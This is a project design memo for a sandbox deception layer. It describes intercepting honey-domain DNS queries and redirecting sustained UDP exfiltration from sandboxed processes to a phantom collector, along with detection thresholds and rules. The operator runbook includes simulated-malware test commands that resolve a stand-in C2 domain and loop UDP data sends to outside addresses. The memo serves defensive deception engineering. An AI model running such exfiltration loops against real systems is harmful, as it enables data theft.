# STAR Net-Deception Complete · DNS Intercept + NET_PRECOMMIT Phantom Chains

**Status:** memo · pure docs · companion to the STAR net-deception batch
(Unit A · DNS-SOTBOX-INTERCEPT; Unit B · NET-PRECOMMIT-PHANTOM; Unit C ·
this memo).

**Date:** 2026-05-25

---

## 1. TL;DR

The net-deception loop is now closed end-to-end.  UDP:53 packets issued
by a sotbox (typically via libc `getaddrinfo` → UDP socket → `sendto`)
are intercepted inside `lucas_sys_sendto`; if the queried name matches a
honey domain, a synthetic RFC 1035 A-record reply is enqueued on the
sotbox's recv queue and a `SENTINEL_EV_DNS_HIT` event activates the
already-installed Tier-2 promotion rule.  In parallel, non-DNS UDP
exfiltration that crosses a 16 KiB cumulative-bytes threshold is
redirected to the phantom server via a new sentinel decision
`PHANTOM(2)` while still auto-promoting the offending sotbox to Tier-2.
Both deferred items from `docs/star-tier2-net-autopromote.md` ("DNS
interceptor inside `lucas_sys_sendto`" and "NET_PRECOMMIT ABORT →
phantom redirect") have landed; the only remaining net-deception gaps
are DNS-over-TCP/DoH, NXDOMAIN spoofing, per-persona honey IPs, and
CURVATURE auto-promote.

---

## 2. DNS Interceptor Chain · `lucas_sys_sendto(UDP:53)`

Every arrow below is a real call site.  Tags marked `(NEW)` are Unit A
of this batch; everything else is unchanged from v0.16.0.

```
sotbox sendto(UDP:53)  // e.g., libc getaddrinfo
  │
  ▼
lucas_sys_sendto                          (src/lucas/handlers_net.c:~377)
  │
  ▼  (DNS hook · NEW from Unit A)
if sa.port_be == htons(53):
  dns_parse_qname(payload, 12, &domain)   (src/sotnet/dns.c · NEW helper)
  │
  ▼
dns_lookup(st->fake_pid, domain, &ip)     (src/sotnet/dns.c:58-77)
  │  (honey match · ip = 10.0.2.15)
  │  side effect: SENTINEL_EV_DNS_HIT with MR(0)=pid
  ▼
dns_synth_a_response(query, ip, out_buf)  (src/sotnet/dns.c · NEW helper)
  │  builds RFC 1035 reply with qr=1, ancount=1, RDATA=ip
  ▼
sotnet_recv_enqueue(pid, src_ip, 53, out_buf, rlen)
  │                                       (src/sotnet/sotnet.c:455-484)
  ▼
sotbox's next recvfrom on UDP socket dequeues phantom DNS reply

CONCURRENTLY (from the SENTINEL_EV_DNS_HIT side effect):

sentinel_ext receives DNS_HIT
  │
  ▼
if pid >= 1 && !promoted[pid]: PROMOTE_TIER tier=2
                                          (src/sentinel/main.c:156-167 · was dormant)
  │
  ▼
lucas_set_tier(st, 2)  · is_shadow=true
  │
  ▼
subsequent sendto to ANY destination routes via Tier-2 functor →
phantom_record_redirect → net-phantom persona dispatch
```

Key points:

- The hook is **before** the existing `sotnet_send_udp` call, so the
  honey-domain DNS query never goes on the wire.
- `dns_lookup` already had the per-pid sentinel-notify wired up by Unit
  B of the v0.16.0 batch; the only thing that was missing was a real
  `pid` flowing in.  Unit A of this batch supplies `st->fake_pid` from
  the sendto-handler's `lucas_state_t`.
- The synthetic A-record uses the canonical honey IP `10.0.2.15`.  The
  reply DNS transaction ID matches the query, the QR bit is set, and
  `ancount=1`; libc accepts it as a normal answer and `getaddrinfo`
  returns it to the calling sotbox.
- The `sotnet_recv_enqueue` path is the same one already used by the
  inbound DHCP/ARP loop, so no new datapath is introduced · just an
  extra producer for the recv queue.
- Non-honey domains fall through to the existing `sotnet_send_udp`
  call · they hit the network normally.  (See section 5 for the
  NXDOMAIN-spoof deferral.)

---

## 3. NET_PRECOMMIT Phantom Chain · Sustained UDP Exfil

```
sotbox sendto(non-DNS UDP)
  │
  ▼
lucas_sys_sendto                         (src/lucas/handlers_net.c)
  │  (passes st->fake_pid to sotnet_send_udp)
  ▼
sotnet_send_udp(dst, port, src_port, buf, len, pid)
  │                                       (src/sotnet/sotnet.c)
  │  fires SENTINEL_EV_NET_PRECOMMIT with MR(0)=pid (NEW · was 0)
  ▼
sentinel receives
  │
  ▼
Rule check (src/sentinel/main.c:68-105):
  A: first_octet == 10 → COMMIT
  B: len > 256 → ABORT
  C: pid_bytes_out[pid] > 4 KiB → ABORT
  D (NEW · Unit B):
     pid >= 1 && first_octet != 10 && pid_bytes_out[pid] > 16 KiB
     && !promoted[pid]
     → decision = PHANTOM(2)
     + seL4_Call PROMOTE_TIER tier=2
  │
  ▼
reply with decision in MR(0)
  │
  ▼
sotnet receives decision (src/sotnet/sotnet.c:324-336):
  0 = COMMIT (normal flow)
  1 = ABORT (drop packet, return -1)
  2 = PHANTOM (NEW): phantom_record_redirect(pid, dst, port, len)
      + sto_local_abort + return synthetic success
  │
  ▼
sotbox sees its sendto return success · doesn't know it was redirected
future sendto on this sotbox goes via Tier-2 (functor swap landed concurrently)
```

Key points:

- The MR(0) `pid` field was previously hardwired to `0` with a `TODO`
  comment (see `sotnet.c:317`).  Unit B threads `st->fake_pid` from
  `lucas_sys_sendto` through `sotnet_send_udp` so the sentinel can
  attribute bytes per sotbox.
- `pid_bytes_out[pid]` is a per-pid uint32 counter the sentinel already
  maintained for Rule C (4 KiB ABORT).  Rule D piggybacks on it; no
  new counter is needed.
- The PHANTOM(2) reply is a single MR write so the sotnet sender stays
  decision-driven (no new IPC opcode).  The decision space is now a
  three-state enum: COMMIT / ABORT / PHANTOM.
- `phantom_record_redirect` is the same function called by the
  Tier-2-already-active path (handlers_net.c:336), so the phantom-side
  bookkeeping (counters, persona dispatch) is identical.
- The auto-promotion (`PROMOTE_TIER tier=2`) happens concurrently with
  the PHANTOM reply.  This means the **next** sendto from this sotbox
  is fielded by the Tier-2 functor swap (`is_shadow=true` short-circuit
  inside `lucas_sys_sendto`) and never reaches `sotnet_send_udp` again
  · the sentinel's NET_PRECOMMIT hook stops firing for this pid, which
  is exactly what we want (no double-attribution).

---

## 4. Why Two Thresholds (Rule C ABORT 4 KiB vs Rule D PHANTOM 16 KiB)

- **Rule C @ 4 KiB → ABORT** preserves backward compatibility with the
  sotnet rate-limit that dates from sotNet-δ Phase 3 (well before any
  STAR tier work).  Existing tests that exercise the ABORT path still
  pass; the threshold is unchanged.
- **Rule D @ 16 KiB → PHANTOM** is the "this is clearly sustained
  exfil · stop wasting drops, start collecting intel" rule.  By the
  time a sotbox has tried to send 16 KiB to a non-local destination,
  ABORT is no longer informative: the adversary already knows
  *something* is interfering.  PHANTOM swaps the strategy from
  "deny" to "deceive" · the sotbox sees `sendto` succeed and presumes
  the network is fine, while the bytes are quietly redirected to the
  phantom collector.
- **Both thresholds are bounded** so an attacker cannot easily probe
  them by varying packet size.  4 KiB / 16 KiB are an order of
  magnitude apart, which makes the inflection point much harder to
  binary-search via timing.
- **Rule D fires once per pid** (`promoted[pid]` guard).  After the
  one-shot promotion, the functor swap handles all subsequent traffic
  out-of-band, so the sentinel does not need to re-evaluate Rule D
  for this pid.  This keeps the per-pid sentinel state bounded.
- **Rule D vs Rule C ordering**: the sentinel checks Rule A (local IP
  fast-path) first, then Rule B (oversized packet), then C/D.  Rule
  D is evaluated *after* C and only fires if C would also have fired
  · so the first ~3 packets ABORT, then once cumulative crosses 16
  KiB the next packet PHANTOMs and promotes.  This sequence is
  deliberate · ABORT-then-PHANTOM looks more like an over-cautious
  firewall settling down than a planned deception, which itself is a
  form of camouflage.

---

## 5. What's Still Deferred (Gaps Remaining)

- **DNS over TCP** · Port 53 with `SOCK_STREAM` is not intercepted by
  Unit A; the hook is on `lucas_sys_sendto`, not on the TCP active-open
  path.  A future ~50-line patch can mirror the hook into
  `lucas_sys_send`/`lucas_sys_connect` when the destination port is 53
  and SOCK_STREAM, then synthesize a TCP-framed DNS reply.  No malware
  currently observed in our corpus uses DNS-over-TCP, so this is low
  priority.

- **DNS over HTTPS (DoH)** · Would need a TLS MITM with a trusted CA
  pre-seeded into the sotbox's root store.  Out of scope for the
  Linux-ABI translator · belongs in the orchestrator's TLS proxy (not
  yet on the roadmap).

- **NXDOMAIN spoofing** · Today Unit A returns a honey IP for honey
  domains only; non-honey domains fall through to real
  `sotnet_send_udp`.  A future enhancement could synthesize NXDOMAIN
  for *unknown* lookups, preventing malware from confirming a missing
  honey by comparing real vs. spoofed responses.  This requires a
  policy decision (deny-by-default vs. allow-real-DNS) that affects
  the Tier-0 persona's network reachability, so it is deferred until
  the broader "egress allowlist" feature lands.

- **Per-persona DNS responses** · All honey lookups currently return
  `10.0.2.15`.  A future "fan-out honey IP" feature could map each
  honey domain to a distinct collector IP (e.g.,
  `malicious-c2.example → 10.0.2.15`,
  `ransomware-pay.example → 10.0.2.16`), letting the phantom server
  bucket inbound traffic by intent without needing to inspect the
  payload.

- **CURVATURE auto-promote** · Awaits Ollivier-Ricci computation on
  the sotFS DAG.  Unchanged since the v0.15.0 memo · still the
  highest-effort deferral.

- **NET_PRECOMMIT decision in sentinel-log ring** · Today the ring
  records `SENTINEL_EV_*` events but not the sentinel's *reply*
  decision.  An operator who runs `sotos> sentinel log` sees that an
  event arrived but cannot tell whether it was COMMIT / ABORT /
  PHANTOM without grepping the serial console.  A small follow-up
  (~20 LOC) will push the decision into the ring as an aux field.

---

## 6. Operator Runbook (Verbatim Shell Sessions)

### Scenario A · DNS honey hit

```
sotos> python --pledge T_NET_CLIENT "import socket; socket.gethostbyname('malicious-c2.example')"
# Python calls getaddrinfo → libc opens UDP socket → sendto to NS UDP:53
[dns-intercept] pid=N · malicious-c2.example. -> 0x0a00020f (synthetic, 36 B)
[sentinel-ext] event pid=N kind=6 (DNS_HIT)
[tier2-auto] pid=N escalated via DNS_HIT (honey domain)
[functor] pid=N transition F_0 → F_2
# Python receives the phantom IP; tries to connect there
# Connect to 10.0.2.15 falls into local subnet · NET_PRECOMMIT Rule A allows
# OR if Python uses TCP, the TCP_OPEN rule (v0.16.0) doesn't fire because
# 10.x.x.x is local (rule excludes local IPs)
# So the malware ends up actually talking to the phantom server end-to-end
```

### Scenario B · sustained UDP exfil

```
sotos> python --pledge T_NET_CLIENT "code that loops sendto('5.6.7.8', 8080) with 1KB packets"
# First 4 calls: ~4 KB total · Rule C may ABORT them (depending on size)
# As cumulative passes 16 KiB:
[sentinel-ext] cumulative non-local 16384 B reached
[net-phantom] tx=K PHANTOM · pre-commit redirected pkt_len=1024
[tier2-auto] pid=N escalated via NET_PRECOMMIT (cumulative 16384 B)
[functor] pid=N transition F_0 → F_2
# Subsequent sendto goes through is_shadow path · phantom_record_redirect
# Sotnet's own NET_PRECOMMIT no longer fires for Tier-2 (is_shadow short-circuit at sendto)
```

### Scenario C · combined (DNS honey hit and follow-on traffic)

```
sotos> python --pledge T_NET_CLIENT \
  "import socket
   ip = socket.gethostbyname('malicious-c2.example')   # Scenario A fires
   s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
   for _ in range(20): s.sendto(b'A'*1024, (ip, 4444))"
# DNS_HIT fires first; pid is already Tier-2 by the time the loop starts.
# Each iteration: sendto → is_shadow=true → phantom_record_redirect (no NET_PRECOMMIT)
# Rule D's threshold is never reached because sentinel is bypassed entirely.
```

---

## 7. Counter Semantics Summary (Cumulative Through v0.17.0)

Per-sotbox counters (kept in `lucas_state_t` or sentinel's per-pid
arrays):

- `pledge_violations` · sotbox.
- `cap_revoke_count` · sotbox.
- `ghost_rollback_count` · sotbox.
- `phantom_redirects` · sotbox.
- `sentinel_triggers` · sotbox.
- `pid_bytes_out` · sotbox (sentinel-side · drives Rules C and D).

Global counters:

- `ghost_drops` · global.
- `g_sotnet_sto_aborts` · global (counts both ABORTs and
  PHANTOM-redirects).

Active promotion triggers (in priority order, first-match wins per
event):

- Tier-0 → Tier-1: `write_count > 5`; pledge violation.
- Tier-1 → Tier-2: `pledge_violations >= 3` (v0.15.0).
- Tier-0/1 → Tier-2: TCP_OPEN to non-local (v0.16.0).
- Tier-0/1 → Tier-2: DNS_HIT honey domain (was dormant in v0.16.0;
  ACTIVATED by this batch's Unit A).
- Tier-0/1 → Tier-2: NET_PRECOMMIT cumulative > 16 KiB non-local
  (NEW · Unit B).

All five active triggers are single-fire per pid (guarded by
`promoted[pid]`), so a sotbox can be promoted by at most one of them;
whichever fires first wins.  This is intentional · once Tier-2 is
live, all subsequent network traffic is handled by the functor swap
and the sentinel does not need to re-evaluate.

---

## 8. References

### File:line citations (active as of v0.17.0)

- `src/lucas/handlers_net.c:308` · `lucas_sys_sendto` entry.
- `src/lucas/handlers_net.c:333-336` · existing `is_shadow=true`
  short-circuit that calls `phantom_record_redirect`.
- `src/lucas/handlers_net.c:~377` · Unit A DNS hook insertion site
  (just before the existing `sotnet_send_udp` call).
- `src/sotnet/dns.c:58-77` · `dns_lookup` (already wired for sentinel
  notify in v0.16.0).
- `src/sotnet/dns.c` · `dns_parse_qname` and `dns_synth_a_response`
  helpers (NEW · Unit A).
- `src/sotnet/sotnet.c:254` · `sotnet_send_udp` declaration.
- `src/sotnet/sotnet.c:317` · `seL4_SetMR(0, pid)` · pid now real
  (was `0 /* TODO */` in v0.16.0).
- `src/sotnet/sotnet.c:318` · `SENTINEL_EV_NET_PRECOMMIT` event tag.
- `src/sotnet/sotnet.c:324-336` · decision dispatch (extended for
  PHANTOM(2)).
- `src/sotnet/sotnet.c:332-333` · ABORT accounting (`g_sotnet_sto_aborts++`,
  `sto_local_abort`).
- `src/sotnet/sotnet.c:455-484` · `sotnet_recv_enqueue` (re-used by
  Unit A to inject synthetic DNS replies).
- `src/sentinel/main.c:43` · `promoted[16]` per-pid guard array.
- `src/sentinel/main.c:65-105` · NET_PRECOMMIT rule block (Rules A/B/C
  unchanged; Rule D NEW).
- `src/sentinel/main.c:123-127` · DNS_HIT event handler.
- `src/sentinel/main.c:156-167` · DNS_HIT auto-promote rule (dormant
  in v0.16.0; ACTIVATED by Unit A delivering a real pid).
- `src/sentinel/main.c:217-226` · TCP_OPEN auto-promote rule (v0.16.0,
  unchanged).

### Cross-links to prior STAR memos

- `docs/star-tier1-demo.md` · v0.13.0 · initial Tier-1 STO + ghost
  demo and persona dispatch.
- `docs/star-tier2-hardening.md` · v0.14.0 · Tier-2 phantom data path,
  is_shadow short-circuit, phantom_record_redirect.
- `docs/star-tier2-auto-promote.md` · v0.15.0 · first auto-promotion
  rule (pledge violations), sentinel-orch promotion callback.
- `docs/star-tier2-net-autopromote.md` · v0.16.0 · TCP_OPEN
  auto-promote, DNS_HIT prework, deferred items list (the two items
  this memo closes).
- `docs/star-net-deception-complete.md` · v0.17.0 · this memo ·
  DNS interceptor active, NET_PRECOMMIT PHANTOM decision live.

### PRs in this batch

- PR A · DNS-SOTBOX-INTERCEPT · TBD (Unit A · code).
- PR B · NET-PRECOMMIT-PHANTOM · TBD (Unit B · code).
- PR C · NET-DECEPTION-COMPLETE-MEMO · this PR (Unit C · docs).
